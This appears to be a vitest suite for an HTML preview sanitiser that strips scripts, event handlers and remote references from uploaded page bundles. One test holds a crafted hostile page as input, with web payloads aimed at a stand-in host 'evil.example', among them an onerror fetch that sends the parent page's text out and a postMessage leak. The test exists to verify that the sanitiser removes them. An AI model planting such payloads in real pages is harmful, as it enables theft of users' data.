/*
 * Copyright (c) 2026 Hyperlocalise Pty Ltd
 *
 * Use of this software is governed by the Business Source License 1.1
 * included in this application's LICENSE file.
 *
 * Change Date: Four years after publication of the applicable version.
 *
 * On the Change Date, in accordance with the Business Source License, use
 * of this software will be governed by the GNU General Public License
 * Version 2.0 or later.
 */
// @vitest-environment happy-dom

import { readdirSync, readFileSync, statSync } from "node:fs";
import path from "node:path";

import { describe, expect, it } from "vite-plus/test";

import {
  htmlPreviewFileType,
  type HtmlPreviewBundle,
  type HtmlPreviewFile,
} from "./html-preview-bundle";
import {
  buildHtmlPreviewDocument,
  HTML_PREVIEW_CONTENT_SECURITY_POLICY,
  HTML_PREVIEW_IFRAME_SANDBOX,
  rewriteHtmlPreviewCss,
  type HtmlPreviewObjectUrls,
} from "./html-preview-document";
import { parsePreviewBundleManifest } from "./preview-bundle-manifest";

// The fixtures go-svc's validator is tested with: one Storybook capture and one page
// written by hand. Both render through the same code.
const FIXTURES = path.resolve(__dirname, "../../../../../internal/previewbundle/testdata/fixtures");

function listFiles(dir: string, prefix = ""): string[] {
  return readdirSync(dir).flatMap((name) => {
    const full = path.join(dir, name);
    const relative = prefix ? `${prefix}/${name}` : name;
    return statSync(full).isDirectory() ? listFiles(full, relative) : [relative];
  });
}

function bundleFromFiles(files: Record<string, string | Uint8Array>): HtmlPreviewBundle {
  const map = new Map<string, HtmlPreviewFile>();
  for (const [name, content] of Object.entries(files)) {
    const type = htmlPreviewFileType(name);
    if (!type) continue;
    const bytes = typeof content === "string" ? new TextEncoder().encode(content) : content;
    map.set(name, { path: name, kind: type.kind, contentType: type.contentType, bytes });
  }
  const raw = JSON.parse(new TextDecoder().decode(map.get("manifest.json")!.bytes));
  return { manifest: parsePreviewBundleManifest(raw)!, files: map };
}

function fixtureBundle(name: string) {
  const dir = path.join(FIXTURES, "valid", name);
  const files: Record<string, Uint8Array> = {};
  for (const file of listFiles(dir))
    files[file] = new Uint8Array(readFileSync(path.join(dir, file)));
  return bundleFromFiles(files);
}

const manifest = {
  format: "hlpreview",
  version: 1,
  source: { type: "html", screenId: "crafted" },
  locale: "en",
  viewport: { width: 400, height: 300 },
  nodes: [{ id: "n1", key: "greeting" }],
};

/** Object URLs that record what was made and revoked, with the blob's text. */
function recordingUrls() {
  const made = new Map<string, Blob>();
  const revoked: string[] = [];
  let next = 0;
  const urls: HtmlPreviewObjectUrls = {
    create: (blob) => {
      const url = `blob:preview/${(next += 1)}`;
      made.set(url, blob);
      return url;
    },
    revoke: (url) => revoked.push(url),
  };
  return { urls, made, revoked };
}

function parse(html: string) {
  return new DOMParser().parseFromString(html, "text/html");
}

describe("buildHtmlPreviewDocument", () => {
  it("renders the Storybook fixture with only bundle files, through object URLs", async () => {
    const { urls, made } = recordingUrls();
    const page = buildHtmlPreviewDocument(fixtureBundle("storybook-button"), { urls });
    const doc = parse(page.html);

    expect(doc.querySelectorAll("script")).toHaveLength(0);
    expect(doc.querySelector("[onclick]")).toBeNull();
    // The policy comes first, before anything it governs.
    const policy = doc.head.firstElementChild;
    expect(policy?.getAttribute("http-equiv")).toBe("Content-Security-Policy");
    expect(policy?.getAttribute("content")).toBe(HTML_PREVIEW_CONTENT_SECURITY_POLICY);
    // The Google Fonts stylesheet and the favicon are gone; the bundle stylesheet stays.
    const links = [...doc.querySelectorAll("link")];
    expect(links.map((link) => link.getAttribute("rel"))).toEqual(["stylesheet"]);
    expect(links[0]?.getAttribute("href")).toMatch(/^blob:preview\//);
    // Links to other pages lose their target; the mapped nodes stay.
    expect(doc.querySelector('[data-hl-node="n3"]')?.hasAttribute("href")).toBe(false);
    expect([...doc.querySelectorAll("[data-hl-node]")].map((node) => node.textContent)).toEqual([
      "Buy now",
      "Free returns within 30 days",
      "Buy now",
    ]);
    const image = doc.querySelector("img");
    expect(image?.getAttribute("src")).toMatch(/^blob:preview\//);
    expect(image?.getAttribute("srcset")).toMatch(/^blob:preview\/\d+ 1x, blob:preview\/\d+ 2x$/);

    // The stylesheet's own references resolve against its folder; the remote @import is emptied.
    const css = await made.get(links[0]!.getAttribute("href")!)!.text();
    expect(css).toMatch(/url\("blob:preview\/\d+"\) no-repeat/);
    expect(css).toContain('@import url("")');
    expect(css).not.toContain("cdn.example.com");
    expect(page.screenshotUrl).toMatch(/^blob:preview\//);
  });

  it("renders the hand-authored fixture through the same code", () => {
    const { urls } = recordingUrls();
    const page = buildHtmlPreviewDocument(fixtureBundle("hand-authored-pricing"), { urls });
    const doc = parse(page.html);

    expect(doc.documentElement.getAttribute("dir")).toBe("rtl");
    const style = [...doc.querySelectorAll("style")].map((element) => element.textContent).join("");
    expect(style).toMatch(/src: url\("blob:preview\/\d+"\) format\("woff2"\)/);
    expect(style).toMatch(/background-image: url\("blob:preview\/\d+"\)/);
    expect(doc.querySelector('[data-hl-node="plan-cta"]')?.textContent).toBe("Start free trial");
    expect(page.screenshotUrl).toBeNull();
  });

  it("leaves nothing in crafted content that could run, navigate or send a request", async () => {
    const { urls, made } = recordingUrls();
    const page = buildHtmlPreviewDocument(
      bundleFromFiles({
        "manifest.json": JSON.stringify(manifest),
        "index.html": `<!DOCTYPE html><html><head>
<base href="https://evil.example/">
<meta http-equiv="refresh" content="0;url=https://evil.example/r">
<meta name="referrer" content="unsafe-url">
<link rel="prefetch" href="https://evil.example/p">
<link rel="stylesheet" href="https://evil.example/s.css">
<link rel="stylesheet" href="theme.css">
<style>@import "https://evil.example/i.css"; .a{background:\\75 rl(https://evil.example/escaped)} .b{background:url( //evil.example/u )}</style>
</head><body>
<p data-hl-node="n1" onmouseover="parent.document.title='x'">Hello</p>
<img src="x" onerror="fetch('https://evil.example/e?'+parent.document.body.innerText)">
<img src="https://evil.example/pixel.png" srcset="https://evil.example/a.png 1x">
<a href="javascript:alert(1)">a</a><a href="https://evil.example/n">b</a><a href="#top">c</a>
<iframe srcdoc="<script>alert(1)</script>"></iframe>
<object data="https://evil.example/o"></object><embed src="https://evil.example/e">
<form action="https://evil.example/f"><button formaction="https://evil.example/g" autofocus>Go</button></form>
<svg><a href="https://evil.example/svg"><text>t</text></a><image href="https://evil.example/i.png"/><animate attributeName="href" to="javascript:alert(1)"/></svg>
<div style="background-image:url('https://evil.example/style')">x</div>
<script>parent.postMessage(document.body.innerText,'*')</script>
<!-- <script>alert(1)</script> -->
</body></html>`,
        "theme.css": `@import url(https://evil.example/t.css); .c{background:url(evil.png)}`,
      }),
      { urls },
    );

    const stylesheets = await Promise.all([...made.values()].map((blob) => blob.text()));
    for (const text of [page.html, ...stylesheets]) {
      expect(text).not.toContain("evil.example");
      expect(text.toLowerCase()).not.toContain("javascript:");
    }
    const doc = parse(page.html);
    expect(doc.querySelectorAll("script, iframe, object, embed, base, animate")).toHaveLength(0);
    for (const element of doc.querySelectorAll("*")) {
      for (const attribute of element.attributes) {
        expect(attribute.name.startsWith("on")).toBe(false);
        expect(["formaction", "action", "autofocus", "srcdoc"]).not.toContain(attribute.name);
      }
    }
    expect(doc.querySelector('meta[http-equiv="refresh"]')).toBeNull();
    expect(doc.querySelector('meta[name="referrer"]')?.getAttribute("content")).toBe("no-referrer");
    expect(doc.querySelector('a[href="#top"]')).not.toBeNull();
    expect(page.html).not.toContain("<!--");
  });

  it("keeps a stylesheet's media query so print and width rules stay conditional", () => {
    const { urls } = recordingUrls();
    const page = buildHtmlPreviewDocument(
      bundleFromFiles({
        "manifest.json": JSON.stringify(manifest),
        "index.html": `<!DOCTYPE html><html><head>
<link rel="stylesheet" href="print.css" media="print" onload="x()">
<link rel="stylesheet" href="screen.css">
</head><body><p data-hl-node="n1">Hello</p></body></html>`,
        "print.css": "p{display:none}",
        "screen.css": "p{color:red}",
      }),
      { urls },
    );
    const links = Array.from(parse(page.html).querySelectorAll("link"));
    expect(links.map((link) => link.getAttribute("media"))).toEqual(["print", null]);
    expect(links[0]?.hasAttribute("onload")).toBe(false);
  });

  it("frames the page without scripts and lets it load nothing but object URLs", () => {
    expect(HTML_PREVIEW_IFRAME_SANDBOX).toBe("allow-same-origin");
    const directives = Object.fromEntries(
      HTML_PREVIEW_CONTENT_SECURITY_POLICY.split(";").map((directive) => {
        const [name = "", ...values] = directive.trim().split(/\s+/);
        return [name, values.join(" ")];
      }),
    );
    expect(directives).toMatchObject({
      "default-src": "'none'",
      "script-src": "'none'",
      "connect-src": "'none'",
      "form-action": "'none'",
      "base-uri": "'none'",
      "img-src": "blob:",
      "font-src": "blob:",
    });
  });

  it("revokes every object URL it made once disposed", () => {
    const { urls, made, revoked } = recordingUrls();
    const page = buildHtmlPreviewDocument(fixtureBundle("storybook-button"), { urls });
    page.dispose();
    page.dispose();
    expect(revoked.sort()).toEqual([...made.keys()].sort());
  });
});

describe("rewriteHtmlPreviewCss", () => {
  const toUrl = (value: string) => (value === "a.png" ? "blob:a" : null);

  it("rewrites url() in both forms and keeps other strings", () => {
    expect(rewriteHtmlPreviewCss(`.a{background:url(a.png)}`, toUrl)).toBe(
      `.a{background:url("blob:a")}`,
    );
    expect(rewriteHtmlPreviewCss(`.a{background:URL( 'a.png' )}`, toUrl)).toBe(
      `.a{background:url("blob:a" )}`,
    );
    expect(rewriteHtmlPreviewCss(`.a::before{content:"a.png and more"}`, toUrl)).toBe(
      `.a::before{content:"a.png and more"}`,
    );
    expect(rewriteHtmlPreviewCss(`.a{filter:url(#blur)}`, toUrl)).toBe(`.a{filter:url("#blur")}`);
  });

  it("empties references to anything outside the bundle, escaped or commented", () => {
    expect(rewriteHtmlPreviewCss(`.a{background:url(https://x.test/a)}`, toUrl)).toBe(
      `.a{background:url("")}`,
    );
    expect(rewriteHtmlPreviewCss(`.a{background:u\\72l(https://x.test/a)}`, toUrl)).toBe(
      `.a{background:url("")}`,
    );
    expect(rewriteHtmlPreviewCss(`@import 'https://x.test/a.css';`, toUrl)).toBe(`@import "";`);
    expect(rewriteHtmlPreviewCss(`/* url(https://x.test) */`, toUrl)).toBe(
      `/* url(https://x.test) */`,
    );
  });

  it("keeps a stylesheet inside its style element", () => {
    expect(rewriteHtmlPreviewCss(`.a{content:"</style><script>"}`, toUrl)).toBe(
      `.a{content:"<\\/style><script>"}`,
    );
  });
});
